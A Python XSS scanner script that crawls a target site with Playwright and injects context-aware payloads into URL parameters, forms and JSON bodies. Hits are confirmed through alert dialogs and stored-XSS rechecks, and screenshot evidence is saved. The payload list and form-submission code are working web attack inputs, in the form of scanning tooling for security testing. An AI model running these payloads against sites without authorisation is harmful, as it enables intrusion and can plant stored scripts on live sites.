import asyncio, json, random, string, sys, os, time, argparse, re
from urllib.parse import urlparse, urljoin, parse_qs, urlencode
from bs4 import BeautifulSoup
from playwright.async_api import async_playwright
from colorama import Fore, Style, init

init(autoreset=True)

# ───────────────────────── Helpers ─────────────────────────
def clear_screen():
    os.system("cls" if os.name == "nt" else "clear")

def banner():
    print(Fore.CYAN + r"""
   _  _____________________ _____
  | |/_/ ___/ ___/ ___/ __ `/ __ \
 _>  <(__  |__  ) /__/ /_/ / / / /
/_/|_/____/____/\___/\__,_/_/ /_/
                        by pangeran 2.0
""")

def info(msg):
    print(Fore.BLUE + "[*] " + msg)

def ok(msg):
    print(Fore.GREEN + "[✓] " + msg)

def warn(msg):
    print(Fore.YELLOW + "[!] " + msg)

def xss(msg):
    print(Fore.RED + "[🔥 XSS] " + msg)


# ───────────────────────── Utils ─────────────────────────
def random_marker():
    return "1337" + ''.join(random.choices(string.digits, k=6))

def payloads(marker):
    """
    Context-aware payload set. Each payload is designed to break out of a
    *specific* HTML context (tag body, double-quoted attr, single-quoted
    attr, unquoted attr, inline JS block) so results tell you not just
    "it's vulnerable" but roughly where/how the reflection happens.
    This is standard coverage for confirming genuine reflected/stored XSS
    — not an obfuscation/WAF-evasion payload set.
    """
    return [
        # tag-body breakout
        f'<script>alert({marker})</script>',
        f'"><svg/onload=alert({marker})>',
        f'"><img src=x onerror=alert({marker})>',
        # double-quoted attribute breakout
        f'" autofocus onfocus=alert({marker}) x="',
        # single-quoted attribute breakout
        f"' autofocus onfocus=alert({marker}) x='",
        # unquoted attribute breakout
        f'x onmouseover=alert({marker}) y=x',
        # inline event already present, try to append
        f'alert({marker})',
        # href/src-style javascript: URI context
        f'javascript:alert({marker})',
        # inline <script> block breakout (closing an existing script tag)
        f'</script><script>alert({marker})</script>',
    ]

def get_payload_list(marker, aggressive=False, use_all=False):
    """
    use_all=True always returns the full context-aware set.
    aggressive=True (and use_all=False) trims to the single fastest,
    highest-hit-rate payload for quick sweeps.
    """
    pls = payloads(marker)
    if use_all:
        return pls
    if aggressive:
        return [pls[0]]
    return pls

def same_domain(u, base):
    return urlparse(u).netloc == urlparse(base).netloc

def matches_exclude(url, patterns):
    return any(re.search(p, url) for p in patterns) if patterns else False

def parse_header_arg(pairs):
    """Turn a list of 'Key: Value' strings into a dict."""
    headers = {}
    for p in pairs or []:
        if ":" not in p:
            warn(f"Ignoring malformed header '{p}' (expected 'Key: Value')")
            continue
        k, v = p.split(":", 1)
        headers[k.strip()] = v.strip()
    return headers

def parse_cookie_arg(raw):
    """Turn 'name=value; name2=value2' into a list of Playwright cookie dicts."""
    if not raw:
        return []
    cookies = []
    for part in raw.split(";"):
        part = part.strip()
        if not part or "=" not in part:
            continue
        name, value = part.split("=", 1)
        cookies.append({"name": name.strip(), "value": value.strip()})
    return cookies


# ───────────────────────── Screenshot evidence ─────────────────────────
async def save_evidence(page, out_dir, marker, kind):
    os.makedirs(out_dir, exist_ok=True)
    fname = f"{int(time.time())}_{marker}_{kind}.png"
    path = os.path.join(out_dir, fname)
    try:
        await page.screenshot(path=path, timeout=5000)
        return path
    except Exception as e:
        warn(f"Screenshot failed: {e}")
        return None


# ───────────────────────── Scan ─────────────────────────
async def scan(target, depth=2, delay=0, headless=False, aggressive=False,
                concurrency=1, exclude=None, headers=None, cookies_raw=None,
                evidence_dir="evidence", report_path="xss_report.ndjson",
                json_body=False, append_report=False):

    visited = set()
    visited_lock = asyncio.Lock()
    results = []
    results_lock = asyncio.Lock()
    exclude = exclude or []

    clear_screen()
    time.sleep(0.1)
    banner()
    info(f"Target      : {target}")
    info(f"Depth       : {depth}")
    info(f"Concurrency : {concurrency}")
    if delay:
        info(f"Delay       : {delay}ms between requests")
    if exclude:
        info(f"Exclude     : {', '.join(exclude)}")
    if headers:
        info(f"Headers     : {len(headers)} custom header(s)")
    if cookies_raw:
        info(f"Cookies     : provided")
    if append_report:
        info(f"Report mode : append")
    else:
        info(f"Report mode : reset")
    print()

    report_dir = os.path.dirname(os.path.abspath(report_path))
    os.makedirs(report_dir, exist_ok=True)
    if not append_report:
        with open(report_path, "w") as f:
            pass

    async with async_playwright() as p:
        browser = None
        ctx = None
        browser = await p.chromium.launch(headless=headless)
        ctx = await browser.new_context(
            extra_http_headers=headers or {},
            ignore_https_errors=True,
        )

        if cookies_raw:
            parsed_target = urlparse(target)
            domain = parsed_target.hostname
            cookie_objs = parse_cookie_arg(cookies_raw)
            for c in cookie_objs:
                c["domain"] = domain
                c["path"] = "/"
            try:
                await ctx.add_cookies(cookie_objs)
            except Exception as e:
                warn(f"Failed to set cookies: {e}")

        sem = asyncio.Semaphore(concurrency)

        async def record_result(page, marker, message, kind, ref_url):
            path = await save_evidence(page, evidence_dir, marker, kind)
            entry = {
                "url": page.url,
                "reference_url": ref_url,
                "kind": kind,
                "marker": marker,
                "message": message,
                "screenshot": path,
                "timestamp": time.time(),
            }
            async with results_lock:
                results.append(entry)
                with open(report_path, "a") as f:
                    f.write(json.dumps(entry) + "\n")
            xss(f"EXECUTED at {page.url}")
            if path:
                print(Style.DIM + f"    Screenshot: {path}")

        async def throttle(page):
            if delay:
                await page.wait_for_timeout(delay)

        async def new_tab_with_dialog_tracker():
            page = await ctx.new_page()
            state = {"marker": None, "triggered": False, "message": None}

            async def on_dialog(d):
                state["triggered"] = True
                state["message"] = d.message
                await d.dismiss()

            page.on("dialog", on_dialog)
            return page, state

        async def test_url_param(url, param, params, ref_url):
            async with sem:
                page, state = await new_tab_with_dialog_tracker()
                try:
                    marker = random_marker()
                    for pl in payloads(marker):
                        q = {k: v[:] for k, v in params.items()}
                        q[param] = [pl]
                        parsed = urlparse(url)
                        test_url = parsed._replace(query=urlencode(q, doseq=True)).geturl()

                        state["marker"] = marker
                        state["triggered"] = False

                        try:
                            await page.goto(test_url, timeout=30000,
                                            wait_until="domcontentloaded")
                        except Exception as e:
                            warn(f"Failed to load test URL: {e}")
                            continue

                        body = await page.content()
                        if marker not in body and not state["triggered"]:
                            await throttle(page)
                            continue

                        await page.wait_for_timeout(800)

                        if state["triggered"] and marker in (state["message"] or ""):
                            await record_result(page, marker, state["message"],
                                                 f"param_{param}", test_url)

                        await throttle(page)
                finally:
                    await page.close()

        async def test_json_body(url, ref_url):
            """Best-effort: try a generic JSON POST with a marker in common
            field names, check if it's reflected back unsanitized in the
            response body (useful for API-backed pages that render JSON
            responses into the DOM client-side)."""
            async with sem:
                page, state = await new_tab_with_dialog_tracker()
                try:
                    marker = random_marker()
                    for pl in payloads(marker)[:3]:  # keep this cheap
                        state["marker"] = marker
                        state["triggered"] = False
                        test_fields = ["name", "comment", "message", "search", "q", "title"]
                        body = {f: pl for f in test_fields}
                        try:
                            resp = await ctx.request.post(
                                url, data=json.dumps(body),
                                headers={"Content-Type": "application/json", **(headers or {})},
                                timeout=15000
                            )
                            text = await resp.text()
                        except Exception:
                            continue
                        if marker in text:
                            info(f"Marker reflected in JSON response from {url} "
                                 f"(manual verification recommended — not browser-confirmed)")
                        await throttle(page)
                finally:
                    await page.close()

        async def test_form(action, param, aggressive_mode, ref_url):
            async with sem:
                page, state = await new_tab_with_dialog_tracker()
                try:
                    marker = random_marker()
                    payload_list = get_payload_list(marker, aggressive=aggressive_mode,
                                                     use_all=not aggressive_mode)

                    for pl in payload_list:
                        state["marker"] = marker
                        state["triggered"] = False

                        try:
                            await page.goto(action, timeout=30000,
                                            wait_until="domcontentloaded")
                        except Exception as e:
                            warn(f"Failed to load form action: {e}")
                            continue

                        try:
                            await page.evaluate(
                                """(args)=>{
                                    const { field, value } = args;
                                    const forms = document.querySelectorAll("form");
                                    if(!forms.length) return;
                                    for(const f of forms){
                                        if(!f.elements[field]) continue;
                                        f.noValidate = true;
                                        for(const el of f.elements){
                                            if(!el.name || el.disabled) continue;
                                            if(el.type === 'file') continue;
                                            el.removeAttribute('required');
                                            el.removeAttribute('pattern');
                                            if(el.type === 'checkbox' || el.type === 'radio'){
                                                el.checked = true;
                                            } else if(el.tagName === 'SELECT'){
                                                if(el.options.length) el.selectedIndex = 0;
                                            } else {
                                                el.value = 'test';
                                            }
                                        }
                                        f.elements[field].value = value;
                                        HTMLFormElement.prototype.submit.call(f);
                                        return;
                                    }
                                }""",
                                {"field": param, "value": pl}
                            )
                            await page.wait_for_timeout(1200)
                        except Exception as e:
                            warn(f"JS submit error: {e}")

                        if not state["triggered"]:
                            try:
                                await page.goto(action, timeout=30000,
                                                wait_until="domcontentloaded")
                                await page.evaluate(
                                    """(args)=>{
                                        const { field, value } = args;
                                        const f = document.querySelector("form");
                                        if(!f) return;
                                        for(const el of f.elements){
                                            if(el.name) el.value = value;
                                        }
                                        HTMLFormElement.prototype.submit.call(f);
                                    }""",
                                    {"field": param, "value": pl}
                                )
                                await page.wait_for_timeout(1200)
                            except Exception as e:
                                warn(f"Fallback submit error: {e}")

                        if state["triggered"] and marker in (state["message"] or ""):
                            await record_result(page, marker, state["message"],
                                                 f"form_{param}", action)

                        if state["triggered"]:
                            continue

                        try:
                            await page.goto(ref_url, timeout=30000,
                                            wait_until="domcontentloaded")
                            await page.wait_for_timeout(1800)
                        except Exception as e:
                            warn(f"Stored-XSS recheck failed: {e}")
                            continue

                        if state["triggered"] and marker in (state["message"] or ""):
                            await record_result(page, marker, state["message"],
                                                 f"stored_form_{param}", ref_url)

                        await throttle(page)
                finally:
                    await page.close()

        async def crawl(url, lvl, crawl_page):
            if lvl > depth:
                return
            async with visited_lock:
                if url in visited or matches_exclude(url, exclude):
                    return
                visited.add(url)

            info(f"Crawling ({lvl}) → {url}")

            try:
                await crawl_page.goto(url, timeout=30000,
                                      wait_until="domcontentloaded")
                html = await crawl_page.content()
            except Exception as e:
                try:
                    html = await crawl_page.content()
                    if not html:
                        warn(f"Failed to load page: {e}")
                        return
                except Exception:
                    warn(f"Failed to load page: {e}")
                    return

            soup = BeautifulSoup(html, "html.parser")
            parsed = urlparse(url)
            params = parse_qs(parsed.query)

            tasks = []
            for param in params:
                tasks.append(test_url_param(url, param, params, url))

            forms = soup.find_all("form")
            for idx, form in enumerate(forms):
                action = urljoin(url, form.get("action") or url)
                if not same_domain(action, target):
                    info(f"Form #{idx+1} skipped (outside target domain) → {action}")
                    continue
                method = form.get("method", "get").lower()
                fields = [
                    i.get("name") for i in form.find_all(["input", "textarea", "select"])
                    if i.get("name")
                ]
                info(f"Form #{idx+1} → {action} ({method.upper()})")
                for param in fields:
                    tasks.append(test_form(action, param, aggressive, url))
                if json_body and method == "post":
                    tasks.append(test_json_body(action, url))

            if tasks:
                await asyncio.gather(*tasks)

            links = []
            for a in soup.find_all("a", href=True):
                link = urljoin(url, a["href"])
                if same_domain(link, target) and not matches_exclude(link, exclude):
                    links.append(link)

            if links:
                crawl_tasks = []
                for link in links:
                    sub_page = await ctx.new_page()
                    crawl_tasks.append(crawl_and_close(link, lvl + 1, sub_page))
                await asyncio.gather(*crawl_tasks)

        async def crawl_and_close(url, lvl, page):
            try:
                await crawl(url, lvl, page)
            finally:
                await page.close()

        root_page = await ctx.new_page()
        await crawl_and_close(target, 0, root_page)
        await browser.close()

        print()
        ok("Scan Finished")
        print(Style.DIM + "────────────────────────────────────────────")
        ok(f"URLs Crawled : {len(visited)}")
        ok(f"XSS Found    : {len(results)}")
        if results:
            ok(f"Evidence dir : {os.path.abspath(evidence_dir)}")
            ok(f"Report file  : {os.path.abspath(report_path)}")
        print()


# ───────────────────────── CLI ─────────────────────────
def nonnegative_int(value):
    ivalue = int(value)
    if ivalue < 0:
        raise argparse.ArgumentTypeError(f"{value} must be >= 0")
    return ivalue


def positive_int(value):
    ivalue = int(value)
    if ivalue < 1:
        raise argparse.ArgumentTypeError(f"{value} must be >= 1")
    return ivalue


if __name__ == "__main__":
    banner()
    ap = argparse.ArgumentParser(
        usage=f"python3 {os.path.basename(sys.argv[0])} [options]"
    )
    ap.add_argument("-u", "--url", required=True, help="Target URL to scan")
    ap.add_argument("-d", "--depth", type=nonnegative_int, default=2, help="Crawl depth (default: 2)")
    ap.add_argument("--delay", type=nonnegative_int, default=0,
                     help="Delay in ms between requests (default: 0)")
    ap.add_argument("--headless", action="store_true", help="Run browser headless")
    ap.add_argument("--aggressive", action="store_true",
                     help="Use only the fastest payload per field instead of the full set")
    ap.add_argument("--concurrency", type=positive_int, default=3,
                     help="Number of parallel browser tabs (default: 3)")
    ap.add_argument("--exclude", action="append", default=[],
                     help="Regex pattern to exclude from crawling/testing "
                          "(repeatable, e.g. --exclude '/logout' --exclude '/delete')")
    ap.add_argument("--header", action="append", default=[],
                     help="Custom header 'Key: Value' (repeatable) — for authenticated scans")
    ap.add_argument("--cookie", default=None,
                     help="Cookie string 'name=value; name2=value2' for authenticated scans")
    ap.add_argument("--evidence-dir", default="evidence",
                     help="Directory to save screenshot evidence (default: ./evidence)")
    ap.add_argument("--report", default="xss_report.ndjson",
                     help="Path to the NDJSON report file (default: ./xss_report.ndjson)")
    ap.add_argument("--append-report", action="store_true",
                     help="Append findings instead of resetting the report before the scan")
    ap.add_argument("--json-body", action="store_true",
                     help="Also probe POST form actions with a raw JSON body "
                          "(reflection-only check, not browser-confirmed)")
    args = ap.parse_args()

    parsed_target = urlparse(args.url)
    if parsed_target.scheme not in ("http", "https") or not parsed_target.netloc:
        warn("Target URL must be a valid http:// or https:// URL")
        sys.exit(1)

    headers = parse_header_arg(args.header)

    asyncio.run(scan(
        args.url,
        depth=args.depth,
        delay=args.delay,
        headless=args.headless,
        aggressive=args.aggressive,
        concurrency=args.concurrency,
        exclude=args.exclude,
        headers=headers,
        cookies_raw=args.cookie,
        evidence_dir=args.evidence_dir,
        report_path=args.report,
        json_body=args.json_body,
        append_report=args.append_report,
    ))